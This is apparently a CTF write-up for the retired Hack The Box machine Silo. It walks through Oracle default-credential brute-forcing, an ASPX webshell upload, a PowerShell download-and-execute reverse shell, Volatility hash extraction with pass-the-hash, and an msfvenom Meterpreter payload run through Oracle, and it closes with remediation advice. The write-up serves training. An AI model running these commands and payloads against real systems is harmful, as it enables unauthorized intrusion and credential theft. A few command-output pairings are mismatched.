# Hack The Box — Silo

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Windows Server 2012 R2 Standard
**Target IP:** 10.10.10.82
**Skills:** Oracle TNS/SID enumeration and default-credential brute-forcing (ODAT), Oracle `UTL_FILE`/`DBMS_ADVISOR` arbitrary file write for ASPX webshell deployment, Nishang PowerShell reverse shell delivery, Windows memory-dump forensics with Volatility (`hashdump`), pass-the-hash authentication, Oracle `EXTERNALTABLE`/`UTL_FILE` abused directly for SYSTEM-level command execution
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Silo is built almost entirely around abusing an Oracle Database instance left with default credentials and running with SYSTEM-level OS privileges. The Oracle Database Attacking Tool (ODAT) does the heavy lifting throughout: first to discover valid SIDs and guess default credentials, then to abuse Oracle's own file-write and external-table features to drop and run code on the Windows host underneath it. Oddly, the box offers two completely independent routes to root: the "intended" path recovers a Windows memory dump referenced in a support ticket, pulls NTLM hashes out of it with Volatility, and pass-the-hashes in as Administrator; the more direct path simply reuses the same Oracle access that gave the initial foothold to drop and execute a second payload as SYSTEM, skipping the forensics entirely.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 80 | Microsoft IIS |
| 135 | msrpc |
| 139 | netbios-ssn |
| 445 | SMB |
| 1521 | Oracle TNS Listener |
| …and others typical of a Windows host | |

Port 80 shows only the default IIS landing page, with nothing found via directory brute-forcing. Port **1521 (Oracle)** stands out as the unusual, high-value target here, since Oracle installations are comparatively rare on CTF-style boxes and carry a long history of default-credential and misconfiguration issues.

### Oracle enumeration (ODAT)
Oracle requires knowing a valid **SID** (System Identifier, effectively the specific database instance name) before any further interaction is possible:
```bash
odat sidguesser -s 10.10.10.82 -p 1521
```
returns valid SIDs `XE` and `XEXDB` (a Metasploit SID-brute module independently corroborates this and finds two additional default/internal SIDs, `PLSExtProc` and `CLRExtProc`, not directly useful here). With a SID known, credential brute-forcing against Oracle's well-documented list of default account/password pairs:
```bash
odat all -s silo.htb -p 1521 -d XE -v
```
recovers Oracle's famous long-standing default credential pair:
```
creds : SCOTT : tiger
```
Connecting directly confirms access, though with limited privileges initially:
```bash
sqlplus SCOTT/tiger@10.10.10.82:1521/XE
select * from user_role_privs;
```
Critically, this account can also connect **`as sysdba`** — Oracle's equivalent of a full administrative session — which unlocks file-system-level operations the base account couldn't otherwise perform:
```bash
sqlplus SCOTT/tiger@10.10.10.82:1521/XE as sysdba
```

## Initial Access

**Technique: Oracle `UTL_FILE`/`DBMS_ADVISOR`-based arbitrary file write to the IIS webroot → ASPX webshell → PowerShell reverse shell**

ODAT exposes Oracle's underlying PL/SQL file-handling packages (`UTL_FILE`, and here specifically the `DBMS_ADVISOR` write primitive) as a convenient file-upload feature — since the Oracle service itself runs with filesystem write access on the host, and `sysdba` sessions can direct that write capability to arbitrary paths, including the IIS webroot. PHP and plain ASP payloads are tried first and don't execute (consistent with this being an IIS/ASP.NET host rather than a PHP-capable one), but an **ASPX** webshell works:
```bash
odat dbmsadvisor -s 10.10.10.82 -d XE -U SCOTT -P tiger --sysdba --putFile C:\\inetpub\\wwwroot lord.aspx /usr/share/webshells/aspx/cmdasp.aspx
```
Requesting the uploaded file directly confirms command execution:
```
http://silo.htb/lord.aspx
```
For a stable, interactive session rather than one-shot command execution through the webshell's UI, a Nishang PowerShell reverse-shell script is hosted and pulled down through the webshell's command field:
```bash
powershell IEX(New-Object Net.WebClient).downloadString('http://10.10.15.48:8083/Invoke-PowerShellTcp.ps1')
```
```bash
nc -nlvp 9001
```
This returns a shell as `phineas`.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique 1 (intended path): Recovering a Windows memory dump from an in-character support ticket, extracting NTLM hashes with Volatility, and pass-the-hash**

Alongside the user flag, `phineas`'s desktop contains `issue.txt` — an in-character support ticket describing a vendor engagement to troubleshoot a Windows/Oracle performance issue, including a **Dropbox link to a full memory dump** and a password, provided "under separate cover." The password as displayed in the plain file (`?%Hm8646uC$`) fails against the Dropbox link — a deliberate detail: viewing the same file **through the webshell** instead reveals the correct character is actually a **pound sterling sign (`£`)**, not a question mark (`£%Hm8646uC$`) — a subtle encoding/font-rendering mismatch between how the file displays locally versus as served, planted specifically to require cross-checking the same content two different ways.

With the correct password, the Dropbox link yields a Windows crash/memory dump file. **Volatility** is used to analyze it entirely offline:
```bash
systeminfo
# OS Name: Microsoft Windows Server 2012 R2 Standard
# OS Version: 6.3.9600 N/A Build 9600
```
confirms the OS build needed to select the correct Volatility profile:
```bash
volatility kdbgscan -f SILO-20180105-221806.dmp
```
identifies the profile as `Win2012R2x64`. With the correct profile known, Volatility's registry-hive-aware hash-dumping functionality extracts the local SAM database's NTLM hashes directly from the memory image — exactly as if the hive had been pulled live from a running host, but recovered entirely from a memory snapshot instead:
```bash
volatility -f SILO-20180105-221806.dmp --profile Win2012R2x64 hivelist
```
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9e730375b7cbcebf74ae46481e07b0c7:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Phineas:1002:aad3b435b51404eeaad3b435b51404ee:8eacdd67b77749e65d3b3d5c110b0969:::
```
Rather than attempting to crack the Administrator hash, it's used directly via **pass-the-hash**, since Windows NTLM authentication accepts a valid hash in place of the underlying plaintext password:
```bash
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:9e730375b7cbcebf74ae46481e07b0c7 administrator@10.10.10.82
```
This returns a shell as SYSTEM.

**Technique 2 (alternate, more direct path): Reusing Oracle access for a second file write + execution, bypassing the forensics entirely**

Since the Oracle service itself runs with SYSTEM-level privileges on the host, the same `sysdba` access already in hand is sufficient on its own to finish the box with no memory-forensics detour at all. The root flag can even be read directly through Oracle's file-read primitive:
```bash
odat ctxsys -s 10.10.10.82 -d XE -U SCOTT -P tiger --sysdba --getFile c:\\users\\administrator\\desktop\\root.txt
```
For a full interactive SYSTEM shell via this route, a Meterpreter payload is generated and uploaded the same way the initial webshell was, then executed through Oracle's **`EXTERNALTABLE`** feature — a legitimate Oracle mechanism for treating external OS files as queryable database tables, which ODAT repurposes here as a code-execution primitive since preparing an external table involves Oracle itself invoking a program against the specified file:
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.14 LPORT=8084 -f exe -o shell.exe
```
```bash
odat utlfile -s 10.10.10.82 -U SCOTT -P tiger -d XE --sysdba --putFile \\temp shell.exe shell.exe
```
```
use exploit/multi/handler
run
```
```bash
odat externaltable -s 10.10.10.82 -U SCOTT -P tiger -d XE --sysdba --exec \\temp shell.exe
```
This returns a shell running as SYSTEM, achieving the identical outcome without ever needing to touch the Dropbox link, Volatility, or password-recovery steps.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Oracle default credentials (`scott/tiger`) left enabled | A well-documented, decades-old default account/password pair was never disabled or changed | Disable or rename default database accounts immediately after installation; enforce unique, strong credentials for every database account |
| Oracle service running with SYSTEM-level OS privileges | The database engine's OS process account had far more privilege than running a database requires | Run database services under a dedicated, least-privilege service account, never SYSTEM/root |
| Oracle file-write/external-table features reachable by a low-privilege-seeming account | `UTL_FILE`/`DBMS_ADVISOR`/`EXTERNALTABLE` access, once `sysdba` was reachable, allowed arbitrary file write and code execution on the underlying host | Restrict `sysdba` connections tightly; disable or heavily restrict PL/SQL packages that allow filesystem interaction unless specifically required |
| Full memory dump stored in an externally accessible location (Dropbox) | A sensitive forensic artifact containing recoverable credential hashes was shared via a consumer file-sharing service rather than a controlled, access-audited channel | Never store memory dumps, crash dumps, or other forensic artifacts containing credential material in general-purpose cloud storage; use access-controlled, audited storage and purge such artifacts once no longer needed |
| NTLM hashes usable via pass-the-hash | Windows accepted a captured NTLM hash for authentication without requiring the underlying plaintext | Disable NTLM authentication in favor of Kerberos where possible; rotate credentials whose hashes may have been exposed |

## Tools Used
- Nmap
- ODAT (Oracle Database Attacking Tool)
- sqlplus
- Metasploit (`auxiliary/admin/oracle/sid_brute`, `multi/handler`)
- msfvenom
- Nishang (`Invoke-PowerShellTcp.ps1`)
- Netcat
- Volatility (memory forensics)
- Impacket `psexec.py`
